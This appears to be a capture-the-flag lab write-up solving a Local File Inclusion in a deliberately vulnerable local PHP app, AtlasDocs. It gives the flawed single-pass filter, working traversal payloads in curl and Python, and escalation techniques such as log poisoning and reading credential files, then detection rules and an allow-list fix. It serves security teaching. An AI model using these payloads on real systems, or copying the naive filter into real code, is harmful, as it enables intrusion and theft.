# Writeup — Aegis Lab 02 · Local File Inclusion (AtlasDocs)

> **Spoiler warning.** This document is the complete solution walkthrough. Try the lab first — the application itself contains progressive hints.

| Field | Value |
|---|---|
| Target | AtlasDocs (PHP 8.1+, no framework, no database) |
| Vulnerability | Local File Inclusion / Path Traversal (CWE-98, CWE-22) |
| Entry point | `GET /index.php?page=` |
| Secret location | `storage/flag.php` (outside the `public/` document root) |
| Flag format | `FLAG{lfi_<32 hex characters>}` (generated at runtime) |
| Default URL | `http://127.0.0.1:8082` |

---

## 1. Summary

The documentation viewer builds an include path from the `page` query parameter:

```php
$filtered = str_replace(['../', '..\\'], '', $requested);
$template = __DIR__ . '/pages/' . $filtered . '.php';
include $template;
```

A single-pass `str_replace()` removes `../` and `..\` once. The payload `....//....//storage/flag` collapses into `../../storage/flag` after that replacement, producing the path:

```text
public/pages/../../storage/flag.php
```

which resolves to `storage/flag.php`. Because the flag file has no `<?php` tags, PHP outputs its content as plain text inside the article layout.

---

## 2. Reconnaissance

### 2.1 Map the application

```bash
curl -s http://127.0.0.1:8082/index.php?page=home | head -n 20
```

Links in the sidebar follow the pattern `index.php?page=<slug>` with slugs `home`, `getting-started`, `security`, and `changelog`. Trying any other value returns the "Document not found" view.

### 2.2 Review the source (white-box)

Open `public/index.php` and `src/bootstrap.php`. Key findings:

- `error_reporting(E_ALL)` is set, but `display_errors=0` keeps PHP warnings out of responses.
- `FLAG_PATH` is defined as `storage/flag.php` outside `public/`.
- The `page` parameter passes through a single `str_replace()` before concatenation.
- `is_file($template)` is checked before `include`; the file must exist for the include to run.
- The `.php` suffix is appended automatically, so traversal must land on a file ending in `.php` — `storage/flag.php` fits perfectly.

### 2.3 Probe the parameter

| Input | Resolved path | Result |
|---|---|---|
| `home` | `public/pages/home.php` | Renders Overview |
| `nope` | `public/pages/nope.php` | 404 view |
| `../storage/flag` | `public/storage/flag.php` (after stripping) | 404 — filter removed the traversal |
| `../../storage/flag` | `public/storage/flag.php`? No: all `../` are stripped | 404 |

The naive probe fails because the filter deletes every literal `../` in a single pass.

---

## 3. Bypassing the filter

The filter and its effect on a crafted string:

```text
input:       . . . . / / . . . . / / s t o r a g e / f l a g
                    ^ ^ ^  ← "../" removed by str_replace()
output:      . . / . . / s t o r a g e / f l a g
             ↑↑↑↑
             "....//" → "../"
```

`str_replace()` performs **one left-to-right pass** over the input. In `....//`, the first match of `../` starts at the third character (`.` `.` `/`), so the first two dots and the final slash survive as `../`. Each `....//` therefore becomes `../`.

Path accounting:

```text
__DIR__            = <root>/public
__DIR__ . '/pages/../../storage/flag.php'
                 = <root>/public/pages/../../storage/flag.php
                 = <root>/storage/flag.php
```

The application root is two levels above `public/pages/`, which is exactly two `../` segments.

---

## 4. Exploitation

### 4.1 Browser

1. Open <http://127.0.0.1:8082/index.php?page=home>.
2. Replace the URL with:

   ```text
   http://127.0.0.1:8082/index.php?page=....//....//storage/flag
   ```

3. The article card now displays the flag, for example `FLAG{lfi_<32 hex>}`.
4. Submit it at <http://127.0.0.1:8082/submit.php>.

### 4.2 curl

```bash
curl -s "http://127.0.0.1:8082/index.php?page=....//....//storage/flag" \
  | grep -o 'FLAG{lfi_[0-9a-f]\{32\}}'
```

URL-encoded form (equivalent; PHP decodes `%2F` back to `/` before the filter runs):

```bash
curl -s "http://127.0.0.1:8082/index.php?page=....%2F%2F....%2F%2Fstorage%2Fflag"
```

### 4.3 Automated exploit

`solution/exploit.py` uses only the Python standard library. It requests the traversal payload, extracts the flag with a strict regex, and optionally submits it:

```bash
python3 solution/exploit.py --url http://127.0.0.1:8082 --submit
```

```text
[*] Target  : http://127.0.0.1:8082
[*] Endpoint: /?page=....//....//storage/flag
[+] Flag recovered: FLAG{lfi_...}
[+] Submission : accepted
```

Useful flags:

| Flag | Effect |
|---|---|
| `--url URL` | Target base URL (default `http://127.0.0.1:8082`) |
| `--payload VALUE` | Override the `page` value |
| `--submit` | POST the recovered flag to `/submit.php` and check acceptance |
| `--json` | Emit a single JSON line (used by the E2E test) |

### 4.4 Python one-liner

```python
import re, urllib.request
body = urllib.request.urlopen(
    "http://127.0.0.1:8082/?page=....//....//storage/flag"
).read().decode()
print(re.search(r"FLAG\{lfi_[0-9a-f]{32}\}", body).group(0))
```

---

## 5. Why it works

1. **Tainted data reaches a dangerous sink.** `$_GET['page']` flows into `include()` with only string replacement in between.
2. **The sanitiser is not idempotent.** Running `str_replace('../', '', …)` once does not guarantee the output is free of `../`; repeated or nested patterns re-form after replacement. The same class of bug appears with `....//`, `..././`, URL encoding tricks when decoding happens after filtering, and case/backslash variants on Windows.
3. **No confinement check.** Even after normalisation, the code never verifies that the final real path lives under `public/pages/`.
4. **`include` renders non-PHP files.** PHP outputs anything outside `<?php … ?>` tags. A secret stored as plain text with a `.php` extension is disclosed the moment it is included, even though PHP never "executes" it.

### Real-world escalation

An LFI with no flag file can still be critical:

- **Source disclosure** via `php://filter/convert.base64-encode/resource=…` (when the sink allows wrapper paths).
- **Credential theft** from `.env`, configuration files, SSH keys, or cloud metadata reachable from the host.
- **RCE chains** such as log poisoning (inject PHP into the web server access log, then include it), session file poisoning, `/proc/self/environ` (old kernels), or uploading an avatar/text file and including it.
- **Local file read** of `/etc/passwd`, `C:\Windows\win.ini`, application configs, and source code.

This is why LFI is treated as high severity even when it "only reads files".

---

## 6. Dynamic flag lifecycle

```text
first request / php scripts/reset.php
        │
        ▼
Flag::rotate()  ──  random_bytes(16) → 32 hex chars
        │
        ▼
storage/flag.php  (plain text, outside web root, git-ignored)
        │
        ├── include via LFI → printed inside the article
        │
        └── Flag::verify($candidate) → hash_equals(current, candidate)
```

- `php scripts/reset.php` rotates the flag; the old value becomes invalid immediately.
- Verification is constant-time (`hash_equals`), and the submit page never reveals the expected flag.
- The PHP server runs with `opcache.enable=0` so a rotation is visible on the very next request.

---

## 7. Detection & logging ideas

If this application were real, useful detection signals would include:

- Query parameters containing traversal fragments: `../`, `..\\`, `....//`, `%2e%2e`, `php://`, `data://`, `/etc/passwd`.
- Requests to `index.php` where `page` contains slashes, dots, null bytes, or wrapper schemes.
- Include failures logged by PHP (`Failed opening ... for inclusion`) — a spike of these from one client is a strong signal.
- File access outside the web root by the PHP worker, observable with auditd/EDR/container runtime sensors.

Example Sigma-style logic (pseudo):

```yaml
title: PHP LFI traversal attempt
logsource: { category: webserver }
detection:
  selection:
    cs-uri-query|contains:
      - '....//'
      - '..%2f'
      - '%2e%2e%2f'
      - 'php://filter'
  condition: selection
```

---

## 8. Remediation preview

Replace the blacklist and concatenation with a server-side allow-list:

```php
$pages = [
    'home'            => __DIR__ . '/pages/home.php',
    'getting-started' => __DIR__ . '/pages/getting-started.php',
    'security'        => __DIR__ . '/pages/security.php',
    'changelog'       => __DIR__ . '/pages/changelog.php',
];

$template = $pages[$_GET['page'] ?? 'home'] ?? null;
if ($template === null) {
    http_response_code(404);
    exit('Document not found');
}
include $template;
```

See [`REMEDIATION.md`](REMEDIATION.md) for the full diff, defence-in-depth controls, and test cases.

---

## 9. References

- OWASP — *Testing for Local File Inclusion* (WSTG-ATHN / WSTG-INPV)
- OWASP Top 10:2021 — A03 Injection, A01 Broken Access Control
- CWE-98: Improper Control of Filename for Include/Require Statement in PHP Program
- CWE-22: Improper Limitation of a Pathname to a Restricted Directory ('Path Traversal')
- PHP Manual — `include`, `realpath()`, `basename()`, `open_basedir`
- PortSwigger Web Security Academy — File path traversal
